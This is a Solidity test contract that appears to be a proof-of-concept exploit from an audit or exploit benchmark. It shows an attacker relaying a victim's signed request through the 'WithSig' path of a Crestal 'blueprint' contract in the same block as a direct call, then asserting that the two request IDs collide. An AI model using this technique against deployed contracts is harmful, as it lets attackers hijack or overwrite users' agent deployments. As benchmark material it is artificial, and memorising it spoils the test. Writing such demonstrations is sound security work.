// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_185_L08_r1 is ExhibitHarness {
    address internal attacker;
    address internal victim;

    uint256 internal constant VICTIM_PK = 0xA11CE;
    string internal constant BASE64_PROPOSAL = "eyJ0eXBlIjoiREEifQ==";
    string internal constant SERVER_URL = "https://app.crestal.network";
    bytes32 internal constant PROJECT_ID = bytes32(uint256(0x1234));

    function exploit() internal override {
        attacker = address(0xA77AC);
        victim = vm.addr(VICTIM_PK);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        _setupPayments();

        // Attacker's direct path.
        vm.prank(attacker);
        bytes32 req1 = blueprint.createAgentWithToken(
            PROJECT_ID,
            BASE64_PROPOSAL,
            address(0),
            SERVER_URL,
            address(mockToken)
        );

        // Victim signs the same deployment digest.
        (bytes memory sig, ) = generateSignature(PROJECT_ID, BASE64_PROPOSAL, SERVER_URL);

        // Relay victim's WithSig path in the same block.
        vm.prank(attacker);
        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
                PROJECT_ID,
                BASE64_PROPOSAL,
                address(0),
                SERVER_URL,
                address(mockToken),
                sig
            )
        );

        assertTrue(ok, "WithSig call reverted: no mixed-path collision/overwrite");

        bytes32 req2 = abi.decode(ret, (bytes32));
        assertEq(req1, req2, "requestID did not collide across direct and WithSig paths");
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);

        mockToken.mint(attacker, 1000e18);
        mockToken.mint(victim, 1000e18);

        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
